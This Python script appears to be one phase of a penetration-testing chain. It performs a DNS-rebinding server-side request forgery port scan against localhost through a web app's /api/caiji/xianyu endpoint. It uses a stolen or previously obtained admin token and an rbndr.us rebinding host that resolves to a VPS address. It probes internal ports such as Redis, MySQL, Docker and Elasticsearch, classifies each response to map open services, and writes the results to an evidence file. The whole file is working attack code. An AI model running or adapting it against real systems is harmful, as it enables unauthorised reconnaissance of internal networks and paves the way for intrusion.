#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase17: DNS-rebinding SSRF port oracle against target 127.0.0.1 via /api/caiji/xianyu + rbndr.us."""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
HOST = "68f89c4b.7f000001.rbndr.us"  # VPS 104.248.156.75 <-> 127.0.0.1
PORTS = [1, 81, 80, 3000, 3001, 8080, 8000, 5000, 9000, 22, 443, 3306, 6379, 27017, 11211, 2375, 9200]
ATTEMPTS = 4
out = []
def classify(j, ms, timed_out):
    msg = ((j or {}).get("msg") or "")
    if "不允许访问" in msg: return "guard_blocked"
    if "network timeout" in msg: return "fetch_timeout_vps"
    if "状态码" in msg or (j or {}).get("code") == 0: return "internal_http"
    if "ECONNREFUSED" in msg or "connect" in msg.lower(): return "internal_err"
    return "other:" + msg[:40]

for port in PORTS:
    got = []
    for i in range(ATTEMPTS):
        url = "http://%s:%d/" % (HOST, port)
        t0 = time.time()
        try:
            r = send("POST", "/api/caiji/xianyu", token=T, json_body={"url": url}, proxy=P, timeout=30)
            j = jbody(r, 500); ms = r.get("ms")
        except Exception as e:
            j = {"err": str(e)}; ms = int((time.time() - t0) * 1000)
        cls = classify(j, ms, ms and ms > 12000)
        got.append({"port": port, "i": i, "ms": ms, "msg": (j or {}).get("msg"), "cls": cls})
        print(port, i, ms, cls, ((j or {}).get("msg") or "")[:90], flush=True)
        time.sleep(0.25)
        # early stop when we have a definitive signal
        if cls in ("internal_http", "internal_err") and sum(1 for g in got if g["cls"] == cls) >= 1 and i >= 1:
            break
    out.append({"port": port, "events": got})
    json.dump(out, open(os.path.join(HERE, "evidence", "p17_rebind_portscan.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
